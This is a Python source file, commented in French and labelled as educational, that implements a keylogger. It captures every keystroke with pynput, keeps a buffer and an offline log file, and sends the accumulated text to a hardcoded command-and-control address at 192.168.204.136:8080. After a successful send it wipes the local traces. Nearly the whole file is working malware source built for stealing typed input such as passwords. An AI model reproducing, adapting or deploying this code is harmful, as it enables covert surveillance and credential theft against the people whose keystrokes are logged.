# -*- coding: utf-8 -*-
"""
Keylogger Éducatif Avancé avec Exfiltration par Buffer et Persistance

Ce script accumule les frappes dans un buffer en mémoire, puis tente 
d'envoyer TOUT le contenu stocké (buffer + logs offline) à chaque nouvelle frappe.
Si l'envoi réussit, le buffer en mémoire et le fichier local sont vidés.
"""

import pynput
from pynput.keyboard import Key, Listener
import requests
import time
import os

# --- Configuration ---
# URL fictive du serveur de Command & Control (C2) pour l'exfiltration
LOG_URL = "http://192.168.204.136:8080/log"
# Nom du fichier de log local (persistance hors ligne)
LOCAL_LOG_FILE = "log_frappes_offline.txt"
# Buffer en mémoire pour stocker les frappes avant l'envoi groupé
keystrokes_buffer = []

# --- Fonctions de gestion des événements ---

def get_key_representation(key):
    """
    Convertit l'objet Key en une chaîne de caractères lisible.
    """
    try:
        # Tente d'obtenir le caractère de la touche (pour les touches normales)
        return key.char
    except AttributeError:
        # Si la touche n'a pas de caractère (touches spéciales)
        
        # On remplace les touches spéciales par des marqueurs lisibles
        if key == Key.space:
            return ' '  # Laisser un simple espace est souvent plus discret
        elif key == Key.enter:
            return '[ENTRÉE]\n'
        elif key == Key.tab:
            return '[TAB]'
        elif key == Key.backspace:
            return '[SUPPR]'
        else:
            # Pour les autres touches spéciales (Ctrl, Alt, Shift, F1, etc.)
            return f'[{str(key).split(".")[-1].upper()}]'

def on_press(key):
    """
    Fonction appelée à chaque pression de touche.
    1. Ajoute la frappe au buffer en mémoire.
    2. Tente d'exfiltrer l'ensemble du buffer + les logs hors ligne accumulés.
    """
    global keystrokes_buffer
    
    key_char = get_key_representation(key)
    
    # 1. Ajouter la frappe au buffer en mémoire
    keystrokes_buffer.append(key_char)
    # print(f"Buffer actuel (mémoire) : {''.join(keystrokes_buffer)}") # Affichage pour le test
    
    # 2. Tenter d'exfiltrer l'ensemble des logs accumulés (mémoire + fichier local)
    exfiltrate_accumulated_logs()


def on_release(key):
    """
    Mécanisme d'arrêt.
    """
    if key == Key.esc:
        print("\n[INFO] Keylogger arrêté par l'utilisateur (touche ESC).")
        return False # Arrête le listener

# --- Fonctions d'Exfiltration/Stockage ---

def write_to_local_log(data):
    """
    Écrit les données dans le fichier de log local.
    """
    try:
        with open(LOCAL_LOG_FILE, "a", encoding="utf-8") as f:
            f.write(data)
        # print(f"[PERSISTANCE] Frappes ajoutées localement dans {LOCAL_LOG_FILE}.")
    except Exception as e:
        print(f"[ERREUR] Échec de l'écriture dans le fichier local: {e}")

def read_local_log():
    """
    Lit et retourne tout le contenu du fichier de log local.
    """
    if not os.path.exists(LOCAL_LOG_FILE) or os.path.getsize(LOCAL_LOG_FILE) == 0:
        return ""
    try:
        with open(LOCAL_LOG_FILE, "r", encoding="utf-8") as f:
            return f.read()
    except Exception as e:
        print(f"[ERREUR] Échec de la lecture du fichier local: {e}")
        return ""

def clear_logs(clear_buffer_memory=True, clear_local_file=True):
    """
    Vide le buffer en mémoire et/ou le fichier local.
    """
    global keystrokes_buffer
    if clear_buffer_memory:
        keystrokes_buffer = []
    
    if clear_local_file:
        try:
            # Ouvre en mode 'w' pour écraser le contenu et le vider
            with open(LOCAL_LOG_FILE, "w", encoding="utf-8") as f:
                f.write("")
            print(f"[NETTOYAGE] Fichier local {LOCAL_LOG_FILE} vidé.")
        except Exception as e:
            print(f"[ERREUR] Échec du vidage du fichier local: {e}")

def send_payload(payload):
    """
    Tente d'envoyer un payload au serveur C2.
    Retourne True en cas de succès, False sinon.
    """
    try:
        response = requests.post(LOG_URL, json=payload, timeout=2)
        if response.status_code == 200:
            print(f"[EXFILTRATION] Logs envoyés avec succès au C2 simulé ({LOG_URL}).")
            return True
        else:
            print(f"[EXFILTRATION] Échec de l'envoi (Code: {response.status_code}).")
            return False
            
    except requests.exceptions.ConnectionError:
        # Le serveur est injoignable (pas d'internet, serveur éteint, etc.)
        print(f"[EXFILTRATION] Échec de la connexion au C2 simulé ({LOG_URL}).")
        return False
    except Exception as e:
        print(f"[EXFILTRATION] Erreur inattendue lors de l'envoi: {e}.")
        return False

def exfiltrate_accumulated_logs():
    """
    Combine les logs du fichier local et du buffer en mémoire, tente de les envoyer,
    et les stocke localement s'il y a échec.
    """
    global keystrokes_buffer

    # 1. Combinaison des logs
    # Les logs du fichier local (hors ligne) viennent en premier pour être récupérés
    offline_logs = read_local_log()
    memory_logs = "".join(keystrokes_buffer)
    
    # Si rien n'est à envoyer (ni hors ligne, ni en mémoire), on s'arrête
    if not offline_logs and not memory_logs:
        return 
    
    # Le message complet à envoyer
    full_log_data = offline_logs + memory_logs
    
    log_status = ""
    if offline_logs:
        log_status = " [INCLUANT OFFLINE]"

    payload = {
        "timestamp": time.strftime("%Y-%m-%d %H:%M:%S") + log_status,
        "keystrokes": full_log_data
    }
    
    # 2. Tentative d'envoi
    if send_payload(payload):
        # Succès : Vider le buffer en mémoire ET le fichier local (tout a été exfiltré)
        print(f"[SUCCÈS] Total des {len(full_log_data)} caractères exfiltrés. Nettoyage...")
        clear_logs(clear_buffer_memory=True, clear_local_file=True)
    else:
        # Échec : Ajouter le contenu du buffer en mémoire au fichier de log local
        # pour éviter la perte des données du buffer en cas d'arrêt du keylogger.
        print(f"[ÉCHEC] Stockage de {len(memory_logs)} caractères supplémentaires dans le fichier local.")
        write_to_local_log(memory_logs)
        # Vider seulement le buffer en mémoire, car son contenu est maintenant dans le fichier local
        clear_logs(clear_buffer_memory=True, clear_local_file=False)

# --- Fonction principale ---

def run_keylogger():
    """
    Démarre le keylogger.
    """
    print("="*65)
    print("KEYLOGGER ÉDUCATIF AVANCÉ - DÉMARRAGE AVEC BUFFER ET PERSISTANCE")
    print("="*65)
    print(f"C2 simulé: {LOG_URL} | Fichier local: {LOCAL_LOG_FILE}")
    print("Appuyez sur la touche 'ESC' pour arrêter le keylogger.")
    print("\n[INFO] Chaque frappe déclenche une TENTATIVE d'envoi de TOUS les logs accumulés.")
    print("[INFO] Si l'envoi échoue, les logs sont mis en sécurité dans le fichier local.")
    print("En attente de frappes...")
    
    # Au démarrage, tenter d'exfiltrer ce qui pourrait déjà être dans le fichier local.
    exfiltrate_accumulated_logs()
    
    # Démarrer le listener de clavier
    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

if __name__ == "__main__":
    run_keylogger()
    print("="*65)
    print("KEYLOGGER ÉDUCATIF AVANCÉ - ARRÊT")
    print("="*65)
